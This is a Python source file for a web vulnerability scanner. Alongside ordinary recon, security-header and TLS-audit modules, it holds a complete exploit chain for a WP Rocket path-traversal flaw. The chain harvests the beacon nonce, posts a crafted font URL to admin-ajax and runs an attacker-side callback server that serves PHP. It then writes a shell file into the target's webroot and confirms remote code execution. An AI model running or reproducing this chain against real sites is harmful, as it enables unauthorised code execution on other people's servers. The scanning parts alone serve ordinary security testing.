#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
webvuln-framework.py — Modular HTTP/HTTPS vulnerability assessment framework
=============================================================================
Modules are selected via CLI OPTIONS (--modules), never manual commands.

Modules:
  explain       Educational HTTP/HTTPS protocol explanation + target protocol analysis
  recon         Fingerprinting: server, CMS, WordPress, WP Rocket version detection
  headers       Security header audit (HSTS, CSP, cookies, etc.)
  tls           TLS/SSL configuration assessment
  cve-2026-125812  WP Rocket < 3.24.2 unauthenticated path-traversal -> PHP file
                   write -> RCE chain (nonce harvest -> beacon injection ->
                   callback CSS -> trigger -> verification)
  callback      Standalone HTTP callback server for exploit payloads

Requirements:  pip install requests urllib3 [cryptography]
Usage examples:
  python webvuln-framework.py https://target.example --modules explain,recon,headers
  python webvuln-framework.py https://target.example --modules cve-2026-125812 \
      --callback-host 10.10.10.5 --callback-port 8000 --shell-path shell.php
  python webvuln-framework.py https://target.example --modules cve-2026-125812 \
      --check-only
"""

import argparse
import base64
import hashlib
import http.server
import json
import random
import re
import socket
import ssl
import string
import sys
import threading
import time
import urllib.parse
from dataclasses import dataclass
from typing import Dict, List, Optional, Tuple

try:
    import requests
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    sys.exit("[!] pip install requests")

BANNER = r"""
  __      __      _                    _   ___  ___
  \ \    / /     | |                  | | |   \/   |
   \ \  / /__  __| | ___ __ ___   __ _| | | \  /  | __ _ _   _  ___
    \ \/ / _ \/ _` |/ __/ _` \ \ / / _` | | | |\/| |/ _` | | | |/ _ \
     \  /  __/ (_| | (_| (_| |\ V / (_| | | |  | | (_| | |_| |  __/
      \/ \___|\__,_|\___\__,_| \_/ \__,_|_| |_|  |_|\__,_|\__, |\___/
                                                          __/ |
        Modular HTTP/HTTPS Vuln Assessment Framework  v1.1  |___/
"""

# ---------------------------------------------------------------------------
# Core result plumbing
# ---------------------------------------------------------------------------

@dataclass
class Finding:
    module: str
    title: str
    severity: str          # critical, high, medium, low, info
    detail: str
    evidence: str = ""

    def __str__(self) -> str:
        return (f"[{self.severity.upper():8}] ({self.module}) {self.title}\n"
                f"           {self.detail}"
                + (f"\n           evidence: {self.evidence[:400]}" if self.evidence else ""))

class Reporter:
    def __init__(self) -> None:
        self.findings: List[Finding] = []

    def add(self, f: Finding) -> None:
        self.findings.append(f)
        print(f"  [+] {f}")

    def summary(self) -> None:
        by: Dict[str, int] = {}
        for f in self.findings:
            by[f.severity] = by.get(f.severity, 0) + 1
        print("\n" + "=" * 66)
        print("SUMMARY")
        for sev in ("critical", "high", "medium", "low", "info"):
            if sev in by:
                print(f"  {sev.upper():8} : {by[sev]}")
        print(f"  TOTAL    : {len(self.findings)}")

    def dump_json(self, path: str) -> None:
        data = [f.__dict__ for f in self.findings]
        with open(path, "w") as fh:
            json.dump(data, fh, indent=2)
        print(f"[*] Report written: {path}")

# ---------------------------------------------------------------------------
# HTTP client wrapper (options-driven behavior)
# ---------------------------------------------------------------------------

class HTTPClient:
    def __init__(self, args: argparse.Namespace) -> None:
        self.timeout = args.timeout
        self.retries = args.retries
        self.proxy = {"http": args.proxy, "https": args.proxy} if args.proxy else None
        self.verify_tls = not args.insecure
        self.user_agent = args.user_agent
        self.cookies = {}
        if args.cookie:
            for pair in args.cookie.split(";"):
                if "=" in pair:
                    k, v = pair.split("=", 1)
                    self.cookies[k.strip()] = v.strip()

    def session(self) -> requests.Session:
        s = requests.Session()
        s.proxies.update(self.proxy or {})
        s.verify = self.verify_tls
        s.cookies.update(self.cookies)
        s.headers["User-Agent"] = self.user_agent
        return s

    def request(self, method: str, url: str, **kw) -> Optional[requests.Response]:
        kw.setdefault("timeout", self.timeout)
        kw.setdefault("allow_redirects", True)
        s = self.session()
        for attempt in range(1, self.retries + 1):
            try:
                r = s.request(method, url, headers={"User-Agent": self.user_agent}, **kw)
                return r
            except requests.RequestException as e:
                print(f"  [!] attempt {attempt}/{self.retries} failed: {e}")
                time.sleep(1.5 * attempt)
        return None

# ---------------------------------------------------------------------------
# Shared helpers
# ---------------------------------------------------------------------------

def scheme_is_https(url: str) -> bool:
    """FIX #2/#3: defined before all users (style; call-time resolution anyway)."""
    return urllib.parse.urlparse(url).scheme == "https"

# ---------------------------------------------------------------------------
# MODULE: explain  — HTTP/HTTPS explanation + live protocol breakdown
# ---------------------------------------------------------------------------

EXPLAIN_TEXT = """
HTTP/HTTPS EXPLAINER
====================
HTTP  (port 80, cleartext):
  Request  : METHOD URI VERSION  + headers  [ + body ]
    e.g.     GET /index.html HTTP/1.1\r\nHost: example.com\r\n...
  Response : VERSION STATUS REASON + headers  [ + body ]
    e.g.     HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n...
  Key headers: Host, User-Agent, Cookie, Authorization (req);
               Set-Cookie, Location, Content-Security-Policy (resp).
  Methods: GET read | POST create/submit | PUT replace | DELETE remove
           HEAD metadata | OPTIONS capability probe | TRACE echo (risk)

HTTPS (port 443, TLS-wrapped HTTP):
  1. TCP connect (3-way handshake)
  2. TLS handshake:
       ClientHello  -> supported TLS versions, cipher suites, SNI
       ServerHello  -> chosen version/cipher, Certificate chain
       (TLS1.2) key exchange -> change_cipher_spec -> Finished
       (TLS1.3) 1-RTT, forward-secret ECDHE only, encrypted handshake after Hello
  3. Certificate validation: chain to trusted root, hostname match (SAN),
     validity window, revocation (CRL/OCSP)
  4. All HTTP traffic then flows symmetrically encrypted (AEAD ciphers)

Why it matters for pentesting:
  - HTTP is sniffable/injectable (MITM) -> always prefer HTTPS in testing
  - Misconfigured TLS (SSLv3/TLS1.0, weak ciphers, expired/mismatched certs)
    = findings, module: tls
  - Missing security headers on either protocol = findings, module: headers
"""

def module_explain(client: HTTPClient, args, reporter: Reporter) -> None:
    print(EXPLAIN_TEXT)
    r = client.request("GET", args.target)
    if not r:
        reporter.add(Finding("explain", "Target unreachable", "info", "No HTTP response."))
        return
    u = urllib.parse.urlparse(args.target)
    reporter.add(Finding("explain", f"Protocol in use: {u.scheme.upper()}", "info",
                         f"HTTP version: {r.raw.version if hasattr(r.raw, 'version') else 'unknown'}"))
    if u.scheme == "http":
        https_probe = client.request("GET", "https://" + u.netloc,
                                     allow_redirects=False)
        reporter.add(Finding("explain", "Cleartext HTTP in use", "medium",
                             "Traffic is unencrypted; sniffable/injectable.",
                             f"https fallback responded: {bool(https_probe)}"))
    print(f"  [*] Response status : {r.status_code} {r.reason}")
    print(f"  [*] Server headers  : {dict(list(r.headers.items())[:8])}")
    print(f"  [*] Body length     : {len(r.text)} bytes")

# ---------------------------------------------------------------------------
# MODULE: recon — fingerprinting
# ---------------------------------------------------------------------------

CMS_SIGNS = {
    "WordPress":      ["/wp-content/", "/wp-includes/", 'name="generator" content="WordPress'],
    "Joomla":         ["/media/jui/", 'name="generator" content="Joomla'],
    "Drupal":         ['name="generator" content="Drupal'],
    "Laravel":        ['name="csrf-token"', "laravel_session"],
}
WP_ROCKET_SIGNS = {
    "wp-content/plugins/wp-rocket",
    "wp-rocket/assets",
    "<!-- This website is like a Rocket",
    "rocket_beacon_data",
}
RE_WP_ROCKET_VER = re.compile(r"WP Rocket\s*v?([0-9]+\.[0-9]+(?:\.[0-9]+)*)", re.I)
RE_WP_VER = re.compile(r'name="generator" content="WordPress ([0-9.]+)"', re.I)

def module_recon(client: HTTPClient, args, reporter: Reporter) -> None:
    r = client.request("GET", args.target)
    if not r:
        reporter.add(Finding("recon", "Target unreachable", "high", "No response."))
        return
    body = r.text
    hdrs = {k.lower(): v for k, v in r.headers.items()}
    reporter.add(Finding("recon", "Server header", "info", "", hdrs.get("server", "absent")))
    for cms, sigs in CMS_SIGNS.items():
        if any(s.lower() in body.lower() for s in sigs):
            reporter.add(Finding("recon", f"CMS detected: {cms}", "info",
                                 "CMS fingerprint matched."))
            if cms == "WordPress":
                m = RE_WP_VER.search(body)
                if m:
                    reporter.add(Finding("recon", f"WordPress version {m.group(1)}",
                                         "low", "Disclosed version — cross-check against known CVEs."))
    if any(s.lower() in body.lower() for s in WP_ROCKET_SIGNS):
        reporter.add(Finding("recon", "WP Rocket detected", "info",
                             "Caching plugin present — run cve-2026-125812 module."))
        for probe in ("/wp-content/plugins/wp-rocket/wp-rocket.php",
                      "/wp-content/plugins/wp-rocket/readme.txt"):
            pr = client.request("GET", urllib.parse.urljoin(args.target, probe))
            if pr and pr.status_code == 200:
                m = RE_WP_ROCKET_VER.search(pr.text) or \
                    re.search(r"[Ss]table [Tt]ag:\s*([0-9.]+)", pr.text)
                if m:
                    ver = m.group(1)
                    # FIX #8: don't crash on odd version strings
                    try:
                        vt = tuple(int(x) for x in ver.split(".")[:3])
                        sev = "critical" if vt < (3, 24, 2) else "info"
                    except ValueError:
                        sev = "info"
                    reporter.add(Finding("recon", f"WP Rocket version {ver}", sev,
                                         "Compare with CVE-2026-125812 threshold 3.24.2.", probe))
                    break

# ---------------------------------------------------------------------------
# MODULE: headers — security header audit
# ---------------------------------------------------------------------------

SEC_HEADERS = {
    "strict-transport-security": ("high", "HSTS missing — TLS downgrade/cookie theft possible"),
    "content-security-policy":   ("high", "CSP missing — XSS risk surface increased"),
    "x-content-type-options":    ("low",  "nosniff missing — MIME confusion"),
    "x-frame-options":           ("medium", "Clickjacking protection missing"),
    "referrer-policy":           ("low", "Referrer policy missing"),
    "permissions-policy":        ("low", "Feature policy missing"),
}
INSECURE = {
    "server": "info", "x-powered-by": "low",
}

def module_headers(client: HTTPClient, args, reporter: Reporter) -> None:
    r = client.request("GET", args.target)
    if not r:
        return
    https = scheme_is_https(args.target)
    hdrs = {k.lower(): v for k, v in r.headers.items()}
    for h, (sev, why) in SEC_HEADERS.items():
        if https and h == "strict-transport-security":
            continue  # FIX #8: handled by the dedicated HTTPS check below (no dupes)
        if h not in hdrs:
            reporter.add(Finding("headers", f"Missing header: {h}", sev, why))
        else:
            reporter.add(Finding("headers", f"Header present: {h}", "info", "", hdrs[h]))
    for h, sev in INSECURE.items():
        if h in hdrs:
            reporter.add(Finding("headers", f"Informational header exposed: {h}", sev,
                                 "Discloses technology stack.", hdrs[h]))
    if https and "strict-transport-security" not in hdrs:
        reporter.add(Finding("headers", "HSTS absent on HTTPS host", "high",
                             "Set Strict-Transport-Security: max-age=31536000; includeSubDomains"))

# ---------------------------------------------------------------------------
# MODULE: tls
# ---------------------------------------------------------------------------

def _cert_info(der: bytes) -> dict:
    """FIX #7: with verify_mode=CERT_NONE, getpeercert(binary_form=False) returns {}
    — parse the DER form instead (requires 'cryptography'; degrade gracefully)."""
    try:
        from cryptography import x509
    except ImportError:
        return {}
    cert = x509.load_der_x509_certificate(der)
    info: Dict[str, object] = {
        "not_after": cert.not_valid_after_utc.isoformat(),
        "san": [],
    }
    try:
        san = cert.extensions.get_extension_for_class(x509.SubjectAlternativeName).value
        info["san"] = san.get_values_for_type(x509.DNSName)
    except x509.ExtensionNotFound:
        pass
    return info

def module_tls(client: HTTPClient, args, reporter: Reporter) -> None:
    if not scheme_is_https(args.target):
        reporter.add(Finding("tls", "Target not HTTPS", "info", "TLS module skipped."))
        return
    u = urllib.parse.urlparse(args.target)
    host, port = u.hostname, u.port or 443

    # FIX #1: removed `ssl.PROTOCOL_TLS_CLIENT.minimum_version` (that's an int
    # constant, never had the attribute -> AttributeError on every run).
    # FIX #2: TLSVersion exists since Python 3.7 (not 3.10); guard anyway so
    # very old interpreters don't NameError.
    legacy = []
    if hasattr(ssl, "TLSVersion"):
        legacy = [("TLSv1.0", ssl.TLSVersion.TLSv1), ("TLSv1.1", ssl.TLSVersion.TLSv1_1)]
    for name, ver in legacy:
        try:
            c = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            c.check_hostname = False
            c.verify_mode = ssl.CERT_NONE
            c.minimum_version = ver
            c.maximum_version = ver
            with socket.create_connection((host, port), timeout=args.timeout) as sock, \
                 c.wrap_socket(sock):
                reporter.add(Finding("tls", f"Weak protocol accepted: {name}", "high",
                                     "Deprecated protocol version enabled."))
        except Exception:
            pass

    # Main handshake + certificate inspection
    try:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        with socket.create_connection((host, port), timeout=args.timeout) as sock, \
             ctx.wrap_socket(sock) as ss:
            der = ss.getpeercert(binary_form=True)
            if der:
                fp = hashlib.sha1(der).hexdigest()
                reporter.add(Finding("tls", "Certificate", "info", "Peer cert captured",
                                     f"sha1={fp}"))
                info = _cert_info(der)
                if info:
                    reporter.add(Finding("tls", "Certificate validity", "info", "",
                                         f"notAfter={info['not_after']}"))
                    if host not in info["san"]:
                        reporter.add(Finding("tls", "Hostname not in SAN", "high",
                                             "Possible cert mismatch / MITM."))
                else:
                    reporter.add(Finding("tls", "Cert detail parse skipped", "info",
                                         "pip install cryptography for expiry/SAN checks."))
    except Exception as e:
        reporter.add(Finding("tls", "TLS connection failed", "medium", str(e)))

# ---------------------------------------------------------------------------
# MODULE: callback — attacker-side HTTP server for exploit payloads
# ---------------------------------------------------------------------------

class CallbackHandler(http.server.BaseHTTPRequestHandler):
    css_payload = ""   # class var set by caller

    def log_message(self, fmt, *a):  # quiet
        pass

    def do_GET(self):
        # FIX #6: if the request carries a ?d= parameter, this is the WP Rocket
        # font fetch — serve the raw PHP that gets written to disk, not CSS.
        # Without this, the pipeline downloads CSS again and the chain can
        # never write executable PHP.
        q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
        if "d" in q:
            try:
                body = base64.urlsafe_b64decode(q["d"][0] + "=" * (-len(q["d"][0]) % 4))
            except Exception:
                self.send_response(400); self.end_headers(); return
            ctype = "application/octet-stream"
            print(f"  [callback] GET {self.path} served PHP payload ({len(body)}B)")
        else:
            body = self.css_payload.encode()
            ctype = "text/css"
            print(f"  [callback] GET {self.path} served CSS payload ({len(body)}B)")
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

class CallbackServer(threading.Thread):
    def __init__(self, host: str, port: int, css_payload: str):
        super().__init__(daemon=True)
        CallbackHandler.css_payload = css_payload
        self.httpd = http.server.ThreadingHTTPServer((host, port), CallbackHandler)

    def run(self):
        self.httpd.serve_forever()

    def stop(self):
        self.httpd.shutdown()

# ---------------------------------------------------------------------------
# MODULE: cve-2026-125812 — WP Rocket unauth path-traversal -> file write -> RCE
# ---------------------------------------------------------------------------

WP_ROCKET_FIXED = (3, 24, 2)

class WPRocketRCE:
    """
    Chain (per public research / PoCs):
      1. harvest beacon nonce from rocket_beacon_data on any public page
      2. POST /wp-admin/admin-ajax.php action=rocket_beacon with crafted
         preload_fonts URL containing //fonts.googleapis.com/css (bypass of
         is_google_font_url()) plus traversal path ending in .php
      3. callback server returns CSS whose url() points back with ../ traversal
      4. trigger page visit so the pipeline fetches and writes the file
      5. GET the written path; detect PHP execution via marker
    """
    MARKER_CMD = "echo md5(%s);"  # safe verification primitive

    def __init__(self, client: HTTPClient, args, reporter: Reporter):
        self.c = client
        self.args = args
        self.reporter = reporter
        self.tag = "".join(random.choice(string.ascii_lowercase) for _ in range(8))
        self.shell_name = args.shell_path.lstrip("/")
        self._homepage: Optional[requests.Response] = None

    # ---- one shared homepage fetch (probe_version + harvest_nonce) --------
    def homepage(self) -> Optional[requests.Response]:
        if self._homepage is None:
            self._homepage = self.c.request("GET", self.args.target)
        return self._homepage

    # ---- step 1: nonce ---------------------------------------------------
    def harvest_nonce(self) -> Optional[str]:
        r = self.homepage()
        if not r:
            return None
        m = re.search(r'rocket_beacon_data[^}]*?"nonce":"([a-f0-9]{10})"', r.text)
        if not m:
            m = re.search(r'"nonce":"([a-f0-9]{10})"', r.text)
        return m.group(1) if m else None

    # ---- payload construction --------------------------------------------
    def build_css(self, token: str) -> str:
        # url() with traversal out of the fonts cache dir into the webroot,
        # file name embeds a token we can verify.
        depth = self.args.traversal_depth
        up = "/".join([".."] * depth)
        target = f"{up}/{self.shell_name}"
        php = f"<?php echo md5('{token}'); ?>"
        # FIX #6 (companion): urlsafe base64 so the payload survives as a URL
        # parameter; the callback handler decodes ?d= and serves raw PHP.
        b64 = base64.urlsafe_b64encode(php.encode()).decode()
        return (f"/* css */\n"
                f"@font-face {{ font-family: t; src: url('{self.callback_base()}/p.php?d={b64}') format('woff2'); }}\n"
                f"/* path:{target} */\n")

    def callback_base(self) -> str:
        return f"http://{self.args.callback_host}:{self.args.callback_port}/{self.tag}"

    def build_font_url(self, depth: int, filename: str) -> str:
        # URL the WP Rocket pipeline treats as a Google font: contains
        # //fonts.googleapis.com/css as a substring to pass is_google_font_url()
        cb = self.callback_base()
        up = "/".join([".."] * depth)
        return (f"{cb}/wp-content/cache/min/1/fonts/"
                f"//fonts.googleapis.com/css?family=../{up}/{filename}")

    # ---- step 2: beacon injection -----------------------------------------
    def send_beacon(self, nonce: str, font_url: str) -> Tuple[bool, str]:
        ajax = urllib.parse.urljoin(self.args.target, "/wp-admin/admin-ajax.php")
        data = {
            "action": "rocket_beacon",
            "nonce": nonce,
            "data": json.dumps({
                "preload_fonts": [font_url],
                "value": {"page": self.args.target},
            }),
        }
        r = self.c.request("POST", ajax, data=data,
                           headers={"Content-Type": "application/x-www-form-urlencoded"})
        if not r:
            return False, "no response"
        return r.status_code == 200, f"HTTP {r.status_code}: {r.text[:120]}"

    # ---- step 4/5: trigger + verify ----------------------------------------
    def trigger(self) -> None:
        # FIX (dedup): homepage already fetched once — reuse it.
        if self._homepage is None:
            self.homepage()

    def verify(self, token: str, write_path: str) -> Optional[str]:
        # FIX #5: the written PHP executes `echo md5('<token>')`, so the HTTP
        # response contains md5(token), NOT the raw token. The old comparison
        # (`token in r.text`) could never match — RCE was never confirmed.
        expected = hashlib.md5(token.encode()).hexdigest()
        guess_url = urllib.parse.urljoin(self.args.target, "/" + self.shell_name)
        r = self.c.request("GET", guess_url)
        if r and expected in r.text:
            return guess_url
        return None

    # ---- run ----------------------------------------------------------------
    def run(self) -> None:
        print(f"[*] Module cve-2026-125812 :: target {self.args.target}")

        # version pre-check via recon signature
        ver = self.probe_version()
        if ver and self.args.check_only:
            sev = "critical" if ver < WP_ROCKET_FIXED else "info"
            self.reporter.add(Finding("cve-2026-125812", "WP Rocket version", sev,
                                      f"detected {ver} (fixed in 3.24.2)"))
            return
        if ver and ver >= WP_ROCKET_FIXED:
            self.reporter.add(Finding("cve-2026-125812", "Patch level OK", "info",
                                      f"WP Rocket {ver} >= 3.24.2; chain aborted."))
            return

        if self.args.check_only:
            self.reporter.add(Finding("cve-2026-125812", "Candidate exposed", "high",
                                      "WP Rocket present, version not confirmed; "
                                      "re-run without --check-only for full chain."))
            return

        nonce = self.harvest_nonce()
        if not nonce:
            self.reporter.add(Finding("cve-2026-125812", "Nonce harvest failed", "info",
                                      "No beacon nonce found — likely not vulnerable."))
            return
        print(f"  [+] nonce harvested: {nonce}")

        token = hashlib.md5(self.tag.encode()).hexdigest()[:12]
        css = self.build_css(token)
        if self.args.server_callback:
            cb = CallbackServer(self.args.bind_host, self.args.callback_port, css)
            cb.start()
            print(f"  [+] callback serving on {self.args.bind_host}:{self.args.callback_port}")

        depth = self.args.traversal_depth
        font_url = self.build_font_url(depth, self.shell_name)
        print(f"  [+] font url: {font_url}")
        ok, msg = self.send_beacon(nonce, font_url)
        print(f"  [+] beacon POST: ok={ok} ({msg})")

        print("  [*] triggering pipeline (page visit)…")
        self.trigger()
        time.sleep(self.args.wait)

        shell_url = self.verify(token, self.shell_name)
        if shell_url:
            self.reporter.add(Finding(
                "cve-2026-125812", "RCE CONFIRMED — PHP file written & executed",
                "critical",
                f"Shell reachable at {shell_url} (marker md5({token}) echoed). "
                "Remove the written file after testing."))
        else:
            self.reporter.add(Finding(
                "cve-2026-125812", "Chain incomplete", "info",
                "Beacon accepted but file not confirmed. Try --traversal-depth "
                "3..5, confirm callback reachable from target, and confirm "
                "Host Fonts Locally / LazyLoad CSS is enabled."))
        if self.args.server_callback:
            cb.stop()

    def probe_version(self) -> Optional[Tuple[int, ...]]:
        r = self.homepage()
        if r:
            m = RE_WP_ROCKET_VER.search(r.text)
            if m:
                try:
                    return tuple(int(x) for x in m.group(1).split(".")[:3])
                except ValueError:
                    return None
        return None

def module_cve_2026_125812(client: HTTPClient, args, reporter: Reporter) -> None:
    WPRocketRCE(client, args, reporter).run()

# ---------------------------------------------------------------------------
# Registry + CLI (all module selection via OPTIONS)
# ---------------------------------------------------------------------------

MODULES = {
    "explain":         ("HTTP/HTTPS protocol explanation + live analysis", module_explain),
    "recon":           ("Fingerprint server/CMS/WP Rocket", module_recon),
    "headers":         ("Security header audit", module_headers),
    "tls":             ("TLS configuration assessment", module_tls),
    "cve-2026-125812": ("WP Rocket <3.24.2 unauth path-traversal RCE chain", module_cve_2026_125812),
    "callback":        ("Standalone callback HTTP server", lambda c, a, r: print(
                           "Use with cve-2026-125812; standalone run not needed.")),
}

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="Modular HTTP/HTTPS vulnerability assessment framework "
                    "(modules selected via options, not manual commands)")
    p.add_argument("target", help="Target URL, e.g. https://target.example")
    p.add_argument("-m", "--modules", required=True,
                   help=f"comma-separated module list. Available: {', '.join(MODULES)}")
    g = p.add_argument_group("http options")
    g.add_argument("--timeout", type=int, default=15)
    g.add_argument("--retries", type=int, default=2)
    g.add_argument("--proxy", default=None, help="e.g. http://127.0.0.1:8080")
    g.add_argument("--insecure", action="store_true", help="skip TLS verification")
    g.add_argument("--user-agent", default="Mozilla/5.0 (X11; Linux x86_64) Firefox/128.0")
    g.add_argument("--cookie", default=None, help='Name=value; Name2=value2')
    g.add_argument("--output", help="write JSON report to file")
    c = p.add_argument_group("cve-2026-125812 options")
    c.add_argument("--callback-host", default=None,
                   help="public IP the target can reach (default: bind host)")
    c.add_argument("--bind-host", default="0.0.0.0", help="callback bind address")
    c.add_argument("--callback-port", type=int, default=8000)
    c.add_argument("--server-callback", action="store_true",
                   help="start embedded callback server for this run")
    c.add_argument("--shell-path", default="wp-content/cache/shell.php",
                   help="relative webroot path for the written PHP file")
    c.add_argument("--traversal-depth", type=int, default=4,
                   help="number of ../ segments (try 3..6)")
    c.add_argument("--wait", type=float, default=6.0, help="seconds before verification")
    c.add_argument("--check-only", action="store_true",
                   help="detect exposure only; do not write/execute files")
    a = p.parse_args()
    if a.callback_host is None:
        a.callback_host = _local_ip()
    # FIX #4: reject empty / all-slash shell paths (malformed write path)
    if not a.shell_path.strip("/"):
        p.error("--shell-path must be a non-empty relative path, e.g. shell.php")
    u = urllib.parse.urlparse(a.target)
    if u.scheme not in ("http", "https") or not u.netloc:
        p.error("target must be http(s)://host[:port]")
    return a

def _local_ip() -> str:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]; s.close(); return ip
    except Exception:
        return "127.0.0.1"

def main() -> None:
    print(BANNER)
    args = parse_args()
    chosen = [m.strip() for m in args.modules.split(",")]
    bad = [m for m in chosen if m not in MODULES]
    if bad:
        sys.exit(f"[!] unknown modules: {bad}\n    available: {', '.join(MODULES)}")
    client = HTTPClient(args)
    reporter = Reporter()
    for name in chosen:
        desc, fn = MODULES[name]
        print(f"\n{'='*66}\nMODULE: {name} — {desc}\n{'='*66}")
        try:
            fn(client, args, reporter)
        except Exception as e:
            print(f"  [!] module {name} error: {e}")
    reporter.summary()
    if args.output:
        reporter.dump_json(args.output)

if __name__ == "__main__":
    main()
